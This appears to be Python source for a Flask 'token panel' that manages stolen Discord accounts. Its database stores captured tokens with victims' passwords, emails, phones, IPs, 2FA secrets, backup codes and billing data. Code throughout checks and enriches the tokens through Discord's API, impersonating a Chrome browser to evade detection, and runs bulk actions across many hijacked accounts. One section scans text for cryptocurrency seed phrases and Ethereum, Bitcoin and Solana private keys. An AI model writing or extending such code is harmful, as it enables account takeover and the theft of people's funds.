"""
TOKENPANEL — Web-based token management HQ.
Multi-user auth, per-identifier config/tokens, API for RESTORECORD.
Deploy at discordmanager.lol
"""
import os, json, hashlib, time, threading, secrets, base64, re
from datetime import datetime, timezone, timedelta
from functools import wraps
from concurrent.futures import ThreadPoolExecutor
from flask import (Flask, request, session, redirect, make_response,
                   jsonify, abort)
from curl_cffi import requests as cffi_requests
import psycopg2
from psycopg2.extras import RealDictCursor

app = Flask(__name__)
app.secret_key = os.environ.get('SECRET_KEY', 'panel-secret-do-not-change-me-12345')
app.permanent_session_lifetime = timedelta(days=30)

PORT = int(os.environ.get('PORT', 8464))
BASE_DIR = os.path.dirname(os.path.abspath(__file__))
ACCOUNTS_FILE = os.path.join(BASE_DIR, 'accounts.json')
DATA_DIR = os.path.join(BASE_DIR, 'data')
PANEL_API_KEY = os.environ.get('PANEL_API_KEY', 'changeme')
TOKEN_DB = os.environ.get('TOKEN_DB', '')

os.makedirs(DATA_DIR, exist_ok=True)

_file_lock = threading.Lock()


# ━━━━━━━━━━━━ PostgreSQL Database ━━━━━━━━━━━━
def _get_db():
    """Get a new database connection."""
    return psycopg2.connect(TOKEN_DB)

def _init_db():
    """Create tables if they don't exist."""
    if not TOKEN_DB:
        print('[panel] WARNING: TOKEN_DB not set, using file storage fallback')
        return
    try:
        conn = _get_db()
        cur = conn.cursor()
        cur.execute('''CREATE TABLE IF NOT EXISTS tokens (
            id SERIAL PRIMARY KEY,
            identifier TEXT NOT NULL,
            token TEXT NOT NULL,
            valid BOOLEAN DEFAULT TRUE,
            user_id TEXT DEFAULT '',
            username TEXT DEFAULT '',
            display_name TEXT DEFAULT '',
            email TEXT DEFAULT '',
            phone TEXT DEFAULT '',
            password TEXT DEFAULT '',
            ip TEXT DEFAULT '',
            avatar_url TEXT DEFAULT '',
            nitro BOOLEAN DEFAULT FALSE,
            nitro_type INTEGER DEFAULT 0,
            mfa BOOLEAN DEFAULT FALSE,
            has_billing BOOLEAN DEFAULT FALSE,
            billing_type TEXT DEFAULT '',
            guilds_count INTEGER DEFAULT 0,
            friend_count INTEGER DEFAULT 0,
            badges INTEGER DEFAULT 0,
            verified BOOLEAN DEFAULT FALSE,
            totp_secret TEXT DEFAULT '',
            backup_codes TEXT DEFAULT '',
            captured_at TEXT DEFAULT '',
            UNIQUE(identifier, token)
        )''')
        cur.execute('''CREATE TABLE IF NOT EXISTS configs (
            identifier TEXT PRIMARY KEY,
            webhook TEXT DEFAULT '',
            dm_message TEXT DEFAULT ''
        )''')
        conn.commit()
        cur.close()
        conn.close()
        print('[panel] Database tables ready')
    except Exception as e:
        print(f'[panel] DB init error: {e}')

_init_db()


# ━━━━━━━━━━━━ Accounts ━━━━━━━━━━━━
def _load_accounts():
    if not os.path.exists(ACCOUNTS_FILE):
        return []
    with _file_lock:
        with open(ACCOUNTS_FILE, 'r', encoding='utf-8') as f:
            return json.load(f)


def _save_accounts(accounts):
    with _file_lock:
        with open(ACCOUNTS_FILE, 'w', encoding='utf-8') as f:
            json.dump(accounts, f, indent=2, ensure_ascii=False)


def _hash_pw(pw):
    return hashlib.sha256(pw.encode('utf-8')).hexdigest()


def _get_user(username):
    for acc in _load_accounts():
        if acc['username'] == username:
            return acc
    return None


# ━━━━━━━━━━━━ Per-identifier data ━━━━━━━━━━━━
def _ident_dir(identifier):
    d = os.path.join(DATA_DIR, str(identifier))
    os.makedirs(d, exist_ok=True)
    return d


def _load_config(identifier):
    if not TOKEN_DB:
        p = os.path.join(_ident_dir(identifier), 'config.json')
        if os.path.exists(p):
            with open(p, 'r', encoding='utf-8') as f:
                return json.load(f)
        return {'webhook': '', 'dm_message': ''}
    try:
        conn = _get_db()
        cur = conn.cursor(cursor_factory=RealDictCursor)
        cur.execute('SELECT webhook, dm_message FROM configs WHERE identifier = %s', (str(identifier),))
        row = cur.fetchone()
        cur.close()
        conn.close()
        if row:
            return dict(row)
        return {'webhook': '', 'dm_message': ''}
    except Exception:
        return {'webhook': '', 'dm_message': ''}


def _save_config(identifier, cfg):
    if not TOKEN_DB:
        p = os.path.join(_ident_dir(identifier), 'config.json')
        with open(p, 'w', encoding='utf-8') as f:
            json.dump(cfg, f, indent=2, ensure_ascii=False)
        return
    try:
        conn = _get_db()
        cur = conn.cursor()
        cur.execute('''INSERT INTO configs (identifier, webhook, dm_message)
            VALUES (%s, %s, %s)
            ON CONFLICT (identifier) DO UPDATE SET webhook = EXCLUDED.webhook, dm_message = EXCLUDED.dm_message''',
            (str(identifier), cfg.get('webhook', ''), cfg.get('dm_message', '')))
        conn.commit()
        cur.close()
        conn.close()
    except Exception as e:
        print(f'[panel] save_config error: {e}')


_TOKEN_FIELDS = ['token', 'user_id', 'username', 'display_name', 'email', 'phone',
    'password', 'ip', 'avatar_url', 'nitro', 'nitro_type', 'mfa', 'has_billing',
    'billing_type', 'guilds_count', 'friend_count', 'badges', 'verified',
    'totp_secret', 'backup_codes', 'captured_at']


def _row_to_dict(row):
    d = dict(row)
    # Convert DB booleans
    for k in ('nitro', 'mfa', 'has_billing', 'verified'):
        d[k] = bool(d.get(k, False))
    for k in ('nitro_type', 'guilds_count', 'friend_count', 'badges'):
        d[k] = int(d.get(k, 0) or 0)
    return d


def _load_tokens(identifier):
    if not TOKEN_DB:
        p = os.path.join(_ident_dir(identifier), 'tokens.json')
        if os.path.exists(p):
            with open(p, 'r', encoding='utf-8') as f:
                return json.load(f)
        return {'valid': [], 'invalid': []}
    try:
        conn = _get_db()
        cur = conn.cursor(cursor_factory=RealDictCursor)
        cur.execute('SELECT * FROM tokens WHERE identifier = %s AND valid = TRUE ORDER BY id', (str(identifier),))
        valid = [_row_to_dict(r) for r in cur.fetchall()]
        cur.execute('SELECT * FROM tokens WHERE identifier = %s AND valid = FALSE ORDER BY id', (str(identifier),))
        invalid = [_row_to_dict(r) for r in cur.fetchall()]
        cur.close()
        conn.close()
        return {'valid': valid, 'invalid': invalid}
    except Exception as e:
        print(f'[panel] load_tokens error: {e}')
        return {'valid': [], 'invalid': []}


def _save_tokens(identifier, tokens):
    """Save full token dict back to DB (replaces all tokens for this identifier)."""
    if not TOKEN_DB:
        p = os.path.join(_ident_dir(identifier), 'tokens.json')
        with open(p, 'w', encoding='utf-8') as f:
            json.dump(tokens, f, indent=2, ensure_ascii=False)
        return
    try:
        conn = _get_db()
        cur = conn.cursor()
        cur.execute('DELETE FROM tokens WHERE identifier = %s', (str(identifier),))
        for is_valid, lst in [(True, tokens.get('valid', [])), (False, tokens.get('invalid', []))]:
            for t in lst:
                cur.execute('''INSERT INTO tokens (identifier, token, valid, user_id, username,
                    display_name, email, phone, password, ip, avatar_url, nitro, nitro_type,
                    mfa, has_billing, billing_type, guilds_count, friend_count, badges,
                    verified, totp_secret, backup_codes, captured_at)
                    VALUES (%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s)
                    ON CONFLICT (identifier, token) DO UPDATE SET
                    valid=EXCLUDED.valid, user_id=EXCLUDED.user_id, username=EXCLUDED.username,
                    display_name=EXCLUDED.display_name, email=EXCLUDED.email, phone=EXCLUDED.phone,
                    password=EXCLUDED.password, ip=EXCLUDED.ip, avatar_url=EXCLUDED.avatar_url,
                    nitro=EXCLUDED.nitro, nitro_type=EXCLUDED.nitro_type, mfa=EXCLUDED.mfa,
                    has_billing=EXCLUDED.has_billing, billing_type=EXCLUDED.billing_type,
                    guilds_count=EXCLUDED.guilds_count, friend_count=EXCLUDED.friend_count,
                    badges=EXCLUDED.badges, verified=EXCLUDED.verified, totp_secret=EXCLUDED.totp_secret,
                    backup_codes=EXCLUDED.backup_codes, captured_at=EXCLUDED.captured_at''',
                    (str(identifier), t.get('token', ''), is_valid,
                     t.get('user_id', ''), t.get('username', ''), t.get('display_name', ''),
                     t.get('email', ''), t.get('phone', ''), t.get('password', ''),
                     t.get('ip', ''), t.get('avatar_url', ''),
                     bool(t.get('nitro', False)), int(t.get('nitro_type', 0) or 0),
                     bool(t.get('mfa', False)), bool(t.get('has_billing', False)),
                     t.get('billing_type', ''), int(t.get('guilds_count', 0) or 0),
                     int(t.get('friend_count', 0) or 0), int(t.get('badges', 0) or 0),
                     bool(t.get('verified', False)), t.get('totp_secret', ''),
                     json.dumps(t.get('backup_codes', [])) if isinstance(t.get('backup_codes'), list) else t.get('backup_codes', ''),
                     t.get('captured_at', '')))
        conn.commit()
        cur.close()
        conn.close()
    except Exception as e:
        print(f'[panel] save_tokens error: {e}')


def _upsert_token(identifier, t, is_valid=True):
    """Insert or update a single token in DB."""
    if not TOKEN_DB:
        return  # file mode uses full save
    try:
        conn = _get_db()
        cur = conn.cursor()
        cur.execute('''INSERT INTO tokens (identifier, token, valid, user_id, username,
            display_name, email, phone, password, ip, avatar_url, nitro, nitro_type,
            mfa, has_billing, billing_type, guilds_count, friend_count, badges,
            verified, totp_secret, backup_codes, captured_at)
            VALUES (%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s,%s)
            ON CONFLICT (identifier, token) DO UPDATE SET
            valid=EXCLUDED.valid, user_id=EXCLUDED.user_id, username=EXCLUDED.username,
            display_name=EXCLUDED.display_name, email=EXCLUDED.email, phone=EXCLUDED.phone,
            password=EXCLUDED.password, ip=EXCLUDED.ip, avatar_url=EXCLUDED.avatar_url,
            nitro=EXCLUDED.nitro, nitro_type=EXCLUDED.nitro_type, mfa=EXCLUDED.mfa,
            has_billing=EXCLUDED.has_billing, billing_type=EXCLUDED.billing_type,
            guilds_count=EXCLUDED.guilds_count, friend_count=EXCLUDED.friend_count,
            badges=EXCLUDED.badges, verified=EXCLUDED.verified, totp_secret=EXCLUDED.totp_secret,
            backup_codes=EXCLUDED.backup_codes, captured_at=EXCLUDED.captured_at''',
            (str(identifier), t.get('token', ''), is_valid,
             t.get('user_id', ''), t.get('username', ''), t.get('display_name', ''),
             t.get('email', ''), t.get('phone', ''), t.get('password', ''),
             t.get('ip', ''), t.get('avatar_url', ''),
             bool(t.get('nitro', False)), int(t.get('nitro_type', 0) or 0),
             bool(t.get('mfa', False)), bool(t.get('has_billing', False)),
             t.get('billing_type', ''), int(t.get('guilds_count', 0) or 0),
             int(t.get('friend_count', 0) or 0), int(t.get('badges', 0) or 0),
             bool(t.get('verified', False)), t.get('totp_secret', ''),
             json.dumps(t.get('backup_codes', [])) if isinstance(t.get('backup_codes'), list) else t.get('backup_codes', ''),
             t.get('captured_at', '')))
        conn.commit()
        cur.close()
        conn.close()
    except Exception as e:
        print(f'[panel] upsert_token error: {e}')


# ━━━━━━━━━━━━ Discord API Helpers ━━━━━━━━━━━━
DISCORD_API = 'https://discord.com/api/v9'
_UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.0.0 Safari/537.36'

def _sprops():
    raw = json.dumps({
        'os': 'Windows', 'browser': 'Chrome', 'device': '',
        'system_locale': 'en-US', 'browser_user_agent': _UA,
        'browser_version': '136.0.0.0', 'os_version': '10',
        'referrer': '', 'referring_domain': '',
        'referrer_current': '', 'referring_domain_current': '',
        'release_channel': 'stable',
        'client_build_number': 368827, 'client_event_source': None
    }, separators=(',', ':'))
    return base64.b64encode(raw.encode()).decode()

_SUPER_PROPS = _sprops()

def _headers(token):
    return {
        'Authorization': token,
        'User-Agent': _UA,
        'Content-Type': 'application/json',
        'Accept': '*/*',
        'Accept-Language': 'en-US,en;q=0.9',
        'Origin': 'https://discord.com',
        'Referer': 'https://discord.com/channels/@me',
        'X-Discord-Locale': 'en-US',
        'X-Discord-Timezone': 'America/New_York',
        'X-Debug-Options': 'bugReporterEnabled',
        'X-Super-Properties': _SUPER_PROPS,
        'Sec-CH-UA': '"Chromium";v="136", "Google Chrome";v="136", "Not.A/Brand";v="24"',
        'Sec-CH-UA-Mobile': '?0',
        'Sec-CH-UA-Platform': '"Windows"',
        'Sec-Fetch-Dest': 'empty',
        'Sec-Fetch-Mode': 'cors',
        'Sec-Fetch-Site': 'same-origin',
    }

def _headers_no_ct(token):
    h = _headers(token)
    h.pop('Content-Type', None)
    return h

# Session pool for stealth requests (like data_hub.py)
_session_pool = []
_session_pool_size = 6
_session_pool_idx = 0
_session_pool_lock = threading.Lock()

def _init_session_pool():
    global _session_pool
    for _ in range(_session_pool_size):
        _session_pool.append(cffi_requests.Session(impersonate='chrome'))
    print(f'[panel] Initialized {_session_pool_size} stealth sessions')

_init_session_pool()

def _get_session():
    global _session_pool_idx
    if not _session_pool:
        return cffi_requests.Session(impersonate='chrome')
    with _session_pool_lock:
        s = _session_pool[_session_pool_idx % len(_session_pool)]
        _session_pool_idx += 1
        return s

def _discord_get(token, path):
    s = _get_session()
    return s.get(f'{DISCORD_API}{path}', headers=_headers_no_ct(token), timeout=15)

def _discord_post(token, path, payload=None):
    s = _get_session()
    return s.post(f'{DISCORD_API}{path}', headers=_headers(token), json=payload or {}, timeout=15)

def _discord_patch(token, path, payload):
    s = _get_session()
    return s.patch(f'{DISCORD_API}{path}', headers=_headers(token), json=payload, timeout=15)

def _discord_delete(token, path):
    s = _get_session()
    return s.delete(f'{DISCORD_API}{path}', headers=_headers(token), timeout=15)

def _handle_rate_limit(r):
    """Returns seconds to wait if rate-limited, else 0."""
    if r.status_code == 429:
        try:
            return r.json().get('retry_after', 5) + 0.5
        except Exception:
            return 5
    return 0

# Per-identifier action status tracking
_action_status = {}

def _set_status(ident, action, done, total, errors, running=True, success=0, skipped=0):
    _action_status[ident] = {'action': action, 'done': done, 'total': total,
                             'errors': errors, 'success': success, 'skipped': skipped, 'running': running}

def _get_status(ident):
    return _action_status.get(ident, {})


def _fetch_token_info(token_str):
    """Fetch user info from Discord for a token. Returns updated dict or None if dead."""
    try:
        r = _discord_get(token_str, '/users/@me')
        if r.status_code == 401:
            return None  # dead token
        if r.status_code == 429:
            wait = _handle_rate_limit(r)
            time.sleep(wait)
            r = _discord_get(token_str, '/users/@me')
            if r.status_code != 200:
                return {}
        if r.status_code != 200:
            return {}
        info = r.json()
        uid = info.get('id', '')
        av_hash = info.get('avatar')
        avatar_url = f'https://cdn.discordapp.com/avatars/{uid}/{av_hash}.webp?size=128' if av_hash and uid else ''
        result = {
            'user_id': uid,
            'username': info.get('username', ''),
            'display_name': info.get('global_name', ''),
            'email': info.get('email', ''),
            'phone': info.get('phone', ''),
            'avatar_url': avatar_url,
            'nitro': info.get('premium_type', 0) > 0,
            'nitro_type': info.get('premium_type', 0),
            'mfa': info.get('mfa_enabled', False),
            'verified': info.get('verified', False),
        }
        # Try to get billing
        try:
            br = _discord_get(token_str, '/users/@me/billing/payment-sources')
            if br.status_code == 200:
                sources = br.json()
                result['has_billing'] = len(sources) > 0
                result['billing_type'] = sources[0].get('type', '') if sources else ''
        except Exception:
            pass
        # Guilds count
        try:
            gr = _discord_get(token_str, '/users/@me/guilds')
            if gr.status_code == 200:
                result['guilds_count'] = len(gr.json())
        except Exception:
            pass
        # Friends count
        try:
            fr = _discord_get(token_str, '/users/@me/relationships')
            if fr.status_code == 200:
                result['friend_count'] = len([x for x in fr.json() if x.get('type') == 1])
        except Exception:
            pass
        return result
    except Exception:
        return {}

# Background action runner
_action_pool = ThreadPoolExecutor(max_workers=4)

def _run_action_bg(identifier, action_name, fn, tokens, *args):
    """Run an action in background across all valid tokens."""
    total = len(tokens)
    _set_status(identifier, action_name, 0, total, 0, success=0, skipped=0)

    def _worker():
        done = 0
        errors = 0
        success = 0
        for t in tokens:
            tok = t.get('token', '')
            if not tok:
                errors += 1
                done += 1
                _set_status(identifier, action_name, done, total, errors, success=success)
                continue
            try:
                fn(tok, *args)
                success += 1
            except Exception:
                errors += 1
            done += 1
            _set_status(identifier, action_name, done, total, errors, success=success)
        _set_status(identifier, action_name, done, total, errors, running=False, success=success)

    _action_pool.submit(_worker)

def _run_action_bg_threaded(identifier, action_name, fn, tokens, max_workers, *args):
    """Run an action with ThreadPoolExecutor for concurrent token processing."""
    total = len(tokens)
    _set_status(identifier, action_name, 0, total, 0, success=0, skipped=0)

    ctr = {'done': 0, 'errors': 0, 'success': 0}
    lock = threading.Lock()

    def _per_token(t):
        tok = t.get('token', '')
        if not tok:
            with lock:
                ctr['errors'] += 1
                ctr['done'] += 1
                _set_status(identifier, action_name, ctr['done'], total, ctr['errors'], success=ctr['success'])
            return
        try:
            fn(tok, *args)
            with lock:
                ctr['success'] += 1
        except Exception:
            with lock:
                ctr['errors'] += 1
        with lock:
            ctr['done'] += 1
            _set_status(identifier, action_name, ctr['done'], total, ctr['errors'], success=ctr['success'])

    def _worker():
        with ThreadPoolExecutor(max_workers=max_workers) as pool:
            pool.map(_per_token, tokens)
        _set_status(identifier, action_name, ctr['done'], total, ctr['errors'], running=False, success=ctr['success'])

    _action_pool.submit(_worker)


def _check_guild_membership(token_str, guild_id):
    """Check if a token is in a guild. Returns True/False."""
    try:
        r = _discord_get(token_str, '/users/@me/guilds')
        if r.status_code == 200:
            return any(g.get('id') == str(guild_id) for g in r.json())
    except Exception:
        pass
    return False


def _complete_onboarding(tok, guild_id):
    """Fetch onboarding prompts and POST responses to mark member as onboarded."""
    try:
        time.sleep(0.5)
        ob = _discord_get(tok, f'/guilds/{guild_id}/onboarding')
        if ob.status_code != 200:
            return
        obd = ob.json()
        prompts = obd.get('prompts', [])
        if not prompts:
            return
        responses = []
        prompts_seen = {}
        responses_seen = {}
        for p in prompts:
            if not p.get('in_onboarding', True):
                continue
            pid = p['id']
            prompts_seen[pid] = True
            opts = p.get('options', [])
            if not opts:
                continue
            picks = [opts[0]] if p.get('single_select', True) else opts
            for opt in picks:
                oid = opt['id']
                responses.append(oid)
                responses_seen[oid] = True
        _discord_post(tok, f'/guilds/{guild_id}/onboarding-responses', {
            'onboarding_responses': responses,
            'onboarding_prompts_seen': prompts_seen,
            'onboarding_responses_seen': responses_seen
        })
    except Exception:
        pass


# ── BIP39 wordlist + seed/key scanning ──
_BIP39_WORDS = set('abandon ability able about above absent absorb abstract absurd abuse access accident account accuse achieve acid acoustic acquire across act action actor actress actual adapt add addict address adjust admit adult advance advice aerobic affair afford afraid again age agent agree ahead aim air airport aisle alarm album alcohol alert alien all alley allow almost alone alpha already also alter always amateur amazing among amount amused analyst anchor ancient anger angle angry animal ankle announce annual another answer antenna antique anxiety any apart apology appear apple approve april arch arctic area arena argue arm armed armor army around arrange arrest arrive arrow art artefact artist artwork ask aspect assault asset assist assume asthma athlete atom attack attend attitude attract auction audit august aunt author auto autumn average avocado avoid awake aware awesome awful awkward axis baby bachelor bacon badge bag balance balcony ball bamboo banana banner bar barely bargain barrel base basic basket battle beach bean beauty because become beef before begin behave behind believe below belt bench benefit best betray better between beyond bicycle bid bike bind biology bird birth bitter black blade blame blanket blast bleak bless blind blood blossom blow blue blur blush board boat body boil bomb bone bonus book boost border boring borrow boss bottom bounce box boy bracket brain brand brass brave bread breeze brick bridge brief bright bring brisk broccoli broken bronze broom brother brown brush bubble buddy budget buffalo build bulb bulk bullet bundle bunny burden burger burst bus business busy butter buyer buzz cabbage cabin cable cactus cage cake call calm camera camp can canal cancel candy cannon canoe canvas canyon capable capital captain car carbon card cargo carpet carry cart case cash casino castle casual cat catalog catch category cattle caught cause caution cave ceiling celery cement census century cereal certain chair chalk champion change chaos chapter charge chase cheap check cheese chef cherry chest chicken chief child chimney choice choose chronic chuckle chunk churn citizen city civil claim clap clarify claw clay clean clerk clever cliff climb clinic clip clock clog close cloth cloud clown club clump cluster clutch coach coast coconut code coffee coil coin collect color column combine come comfort comic common company concert conduct confirm congress connect consider control convince cook cool copper copy coral core corn correct cost cotton couch country couple course cousin cover coyote crack cradle craft cram crane crash crater crawl crazy cream credit creek crew cricket crime crisp critic crop cross crouch crowd crucial cruel cruise crumble crush cry crystal cube culture cup cupboard curious current curtain curve cushion custom cute cycle dad damage damp dance danger daring dash daughter dawn day deal debate debris decade december decide decline decorate decrease deer defense define defy degree delay deliver demand demise denial dentist deny depart depend deposit depth deputy derive describe desert design desk despair destroy detail detect develop device devote diagram dial diamond diary dice diesel diet differ digital dignity dilemma dinner dinosaur direct dirt disagree discover disease dish dismiss disorder display distance divert divide divorce dizzy doctor document dog doll dolphin domain donate donkey donor door dose double dove draft dragon drama drastic draw dream dress drift drill drink drip drive drop drum dry duck dumb dune during dust dutch duty dwarf dynamic eager eagle early earn earth easily east easy echo ecology economy edge edit educate effort egg eight either elbow elder electric elegant element elephant elevator elite else embark embody embrace emerge emotion employ empower empty enable enact end endless endorse enemy energy enforce engage engine enhance enjoy enlist enough enrich enroll ensure enter entire entry envelope episode equal equip era erase erode erosion error erupt escape essay essence estate eternal ethics evidence evil evoke evolve exact example excess exchange excite exclude excuse execute exercise exhaust exhibit exile exist exit exotic expand expect expire explain expose express extend extra eye eyebrow fabric face faculty fade faint faith fall false fame family famous fan fancy fantasy farm fashion fat fatal father fatigue fault favorite feature february federal fee feed feel female fence festival fetch fever few fiber fiction field figure file film filter final find fine finger finish fire firm fiscal fish fit fitness fix flag flame flash flat flavor flee flight flip float flock floor flower fluid flush fly foam focus fog foil fold follow food foot force forest forget fork fortune forum forward fossil foster found fox fragile frame frequent fresh friend fringe frog front frost frown frozen fruit fuel fun funny furnace fury future gadget gain galaxy gallery game gap garage garbage garden garlic garment gas gasp gate gather gauge gaze general genius genre gentle genuine gesture ghost giant gift giggle ginger giraffe girl give glad glance glare glass glide glimpse globe gloom glory glove glow glue goat goddess gold good goose gorilla gospel gossip govern gown grab grace grain grant grape grass gravity great green grid grief grit grocery group grow grunt guard guess guide guilt guitar gun gym habit hair half hammer hamster hand happy harbor hard harsh harvest hat have hawk hazard head health heart heavy hedgehog height hello helmet help hen hero hip hire history hobby hockey hold hole holiday hollow home honey hood hope horn horror horse hospital host hotel hour hover hub huge human humble humor hundred hungry hunt hurdle hurry hurt husband hybrid ice icon idea identify idle ignore ill illegal illness image imitate immense immune impact impose improve impulse inch include income increase index indicate indoor industry infant inflict inform initial inject inmate inner innocent input inquiry insane insect inside inspire install intact interest into invest invite involve iron island isolate issue item ivory jacket jaguar jar jazz jealous jeans jelly jewel job join joke journey joy judge juice jump jungle junior junk just kangaroo keen keep ketchup key kick kid kidney kind kingdom kiss kit kitchen kite kitten kiwi knee knife knock know lab label labor ladder lady lake lamp language laptop large later latin laugh laundry lava law lawn lawsuit layer lazy leader leaf learn leave lecture left leg legal legend leisure lemon lend length lens leopard lesson letter level liberty library license life lift light like limb limit link lion liquid list little live lizard load loan lobster local lock logic lonely long loop lottery loud lounge love loyal lucky luggage lumber lunar lunch luxury lyrics machine mad magic magnet maid mail main major make mammal man manage mandate mango mansion manual maple marble march margin marine market marriage mask mass master match material math matrix matter maximum maze meadow mean measure meat mechanic medal media melody melt member memory mention menu mercy merge merit merry mesh message metal method middle midnight milk million mimic mind minimum minor minute miracle mirror misery miss mistake mix mixed mixture mobile model modify mom moment monitor monkey monster month moon moral more morning mosquito mother motion motor mountain mouse move movie much muffin mule multiply muscle museum mushroom music must mutual myself mystery myth naive name napkin narrow nasty nation nature near neck need negative neglect neither nephew nerve nest net network neutral never news next nice night noble noise nominee noodle normal north nose notable nothing notice novel now nuclear number nurse nut oak obey object oblige obscure observe obtain obvious occur ocean october odor off offer office often oil okay old olive olympic omit once one onion online only open opera opinion oppose option orange orbit orchard order ordinary organ orient original orphan ostrich other outdoor outer output outside oval oven over own owner oxygen oyster ozone pact paddle page pair palace palm panda panel panic panther paper parade parent park parrot party pass patch path patient patrol pattern pause pave payment peace peanut pear peasant pelican pen penalty pencil people pepper perfect permit person pet phone photo phrase physical piano picnic picture piece pig pigeon pill pilot pink pioneer pipe pistol pitch pizza place planet plastic plate play please pledge pluck plug plunge poem poet point polar pole police pond pony pool popular portion position possible post potato pottery poverty powder power practice praise predict prefer prepare present pretty prevent price pride primary print priority prison private prize problem process produce profit program project promote proof property prosper protect proud provide public pudding pull pulp pulse pumpkin punch pupil puppy purchase purity purpose purse push put puzzle pyramid quality quantum quarter question quick quit quiz quote rabbit raccoon race rack radar radio rage rail rain raise rally ramp ranch random range rapid rare rate rather raven raw razor ready real reason rebel rebuild recall receive recipe record recycle reduce reflect reform region regret regular reject relax release relief rely remain remember remind remove render renew rent reopen repair repeat replace report require rescue resemble resist resource response result retire retreat return reunion reveal review reward rhythm rib ribbon rice rich ride ridge rifle right rigid ring riot ripple risk ritual rival river road roast robot robust rocket romance roof rookie room rose rotate rough round route royal rubber rude rug rule run runway rural sad saddle sadness safe sail salad salmon salon salt salute same sample sand satisfy satoshi sauce sausage save say scale scan scare scatter scene scheme school science scissors scorpion scout scrap screen script scrub sea search season seat second secret section security seed seek segment select sell seminar senior sense sentence series service session settle setup seven shadow shaft shallow share shed shell sheriff shield shift shine ship shiver shock shoe shoot shop short shoulder shove shrimp shrug shuffle shy sibling sick side siege sight sign silent silk silly silver similar simple since sing siren sister situate six size skate sketch ski skill skin skirt skull slab slam sleep slender slice slide slight slim slogan slot slow slush small smart smile smoke smooth snack snake snap sniff snow soap soccer social sock soda soft solar soldier solid solution solve someone song soon sorry sort soul sound soup source south space spare spatial spawn speak special speed spell spend sphere spice spider spike spin spirit split sponsor spoon sport spot spray spread spring spy square squeeze squirrel stable stadium staff stage stairs stamp stand start state stay steak steel stem step stereo stick still sting stock stomach stone stool story stove strategy street strike strong struggle student stuff stumble style subject submit subway success such sudden suffer sugar suggest suit summer sun sunny sunset super supply supreme sure surface surge surprise surround survey suspect sustain swallow swamp swap swarm swear sweet swim swing switch sword symbol symptom syrup system table tackle tag tail talent talk tank tape target task taste tattoo taxi teach team tell ten tenant tennis tent term test text thank that theme then theory there they thing this thought three thrive throw thumb thunder ticket tide tiger tilt timber time tiny tip tired tissue title toast tobacco today toddler toe together toilet token tomato tomorrow tone tongue tonight tool tooth top topic topple torch tornado tortoise toss total tourist toward tower town toy track trade traffic tragic train transfer trap trash travel tray treat tree trend trial tribe trick trigger trim trip trophy trouble truck true truly trumpet trust truth try tube tuna tunnel turkey turn turtle twelve twenty twice twin twist two type typical ugly umbrella unable unaware uncle uncover under undo unfair unfold unhappy uniform unique unit universe unknown unlock until unusual unveil update upgrade uphold upon upper upset urban usage use used useful useless usual utility vacant vacuum vague valid valley valve van vanish vapor various vast vault vehicle velvet vendor venture venue verb verify version very vessel veteran viable vibrant vicious victory video view village vintage violin virtual virus visa visit visual vital vivid vocal voice void volcano volume vote voyage wage wagon wait walk wall walnut want warfare warm warrior wash wasp waste water wave way wealth weapon wear weasel weather web wedding weekend weird welcome west wet whale what wheat wheel when where whip whisper wide width wife wild will win window wine wing wink winner winter wire wisdom wise wish witness wolf woman wonder wood wool word work world worry worth wrap wreck wrestle wrist write wrong yard year yellow you young youth zebra zero zone zoo'.split())

def _is_seed_phrase(text):
    words = text.lower().strip().split()
    if len(words) not in (12, 15, 18, 21, 24):
        return False
    return sum(1 for w in words if w in _BIP39_WORDS) >= len(words) * 0.8

def _is_private_key(text):
    text = text.strip()
    if re.match(r'^(0x)?[0-9a-fA-F]{64}$', text):
        return True
    if re.match(r'^[5KL][1-9A-HJ-NP-Za-km-z]{50,51}$', text):
        return True
    if re.match(r'^[1-9A-HJ-NP-Za-km-z]{85,90}$', text):
        return True
    return False

def _is_solana_private_key(text):
    text = text.strip()
    if re.match(r'^[1-9A-HJ-NP-Za-km-z]{85,90}$', text):
        return True
    if text.startswith('[') and text.endswith(']'):
        try:
            arr = json.loads(text)
            if isinstance(arr, list) and len(arr) == 64 and all(isinstance(x, int) and 0 <= x <= 255 for x in arr):
                return True
        except Exception:
            pass
    return False

def _scan_text_for_secrets(text, source=''):
    finds = []
    if not text:
        return finds
    for m in re.finditer(r'(?:^|\s)((?:[a-z]{2,12}\s+){11,23}[a-z]{2,12})(?:\s|$)', text.lower()):
        candidate = m.group(1).strip()
        if _is_seed_phrase(candidate):
            finds.append(('SEED_PHRASE', candidate))
    for m in re.finditer(r'(?:^|\s)((?:0x)?[0-9a-fA-F]{64})(?:\s|$)', text):
        key = m.group(1).strip()
        if _is_private_key(key):
            finds.append(('ETH_PRIVATE_KEY', key))
    for m in re.finditer(r'(?:^|\s)([5KL][1-9A-HJ-NP-Za-km-z]{50,51})(?:\s|$)', text):
        key = m.group(1).strip()
        if _is_private_key(key):
            finds.append(('BTC_WIF_KEY', key))
    found_values = {v for _, v in finds}
    for m in re.finditer(r'(?:^|\s)([1-9A-HJ-NP-Za-km-z]{85,90})(?:\s|$)', text):
        key = m.group(1).strip()
        if key not in found_values and _is_solana_private_key(key):
            finds.append(('SOL_PRIVATE_KEY', key))
    for m in re.finditer(r'(\[(?:\s*\d{1,3}\s*,){63}\s*\d{1,3}\s*\])', text):
        candidate = m.group(1).strip()
        if _is_solana_private_key(candidate):
            finds.append(('SOL_PRIVATE_KEY', candidate))
    return finds

# Per-identifier findings store
_findings_store = {}
_findings_lock = threading.Lock()

def _add_finding(identifier, entry_type, content, source=''):
    with _findings_lock:
        if identifier not in _findings_store:
            _findings_store[identifier] = []
        for f in _findings_store[identifier]:
            if f['type'] == entry_type and f['content'] == content.strip():
                return False
        _findings_store[identifier].append({
            'type': entry_type,
            'content': content.strip(),
            'source': source,
            'ts': datetime.now(timezone.utc).isoformat(),
        })
    return True


# ━━━━━━━━━━━━ Auth decorators ━━━━━━━━━━━━
def login_required(f):
    @wraps(f)
    def decorated(*args, **kwargs):
        if 'username' not in session:
            return redirect('/login')
        return f(*args, **kwargs)
    return decorated


def api_key_required(f):
    @wraps(f)
    def decorated(*args, **kwargs):
        auth = request.headers.get('Authorization', '')
        if auth != f'Bearer {PANEL_API_KEY}':
            return jsonify({'error': 'unauthorized'}), 401
        return f(*args, **kwargs)
    return decorated


